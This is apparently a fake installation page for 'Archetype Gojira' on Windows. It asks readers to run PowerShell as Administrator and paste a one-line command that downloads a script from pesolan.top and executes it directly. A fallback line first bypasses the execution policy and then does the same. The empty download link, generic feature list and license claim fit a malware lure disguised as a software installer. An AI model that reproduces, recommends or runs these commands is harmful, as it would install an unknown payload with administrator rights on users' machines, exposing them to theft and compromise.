# Archetype Gojira Windows Setup Notes

[⬇ Download Archetype Gojira for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Archetype Gojira features on Windows desktop
- Install and configure Archetype Gojira for daily use
- Import, edit, and export with Archetype Gojira tools
- Tune settings and profiles inside Archetype Gojira
- Integrate Archetype Gojira into your existing workflow

## License

MIT. See `LICENSE.txt`.
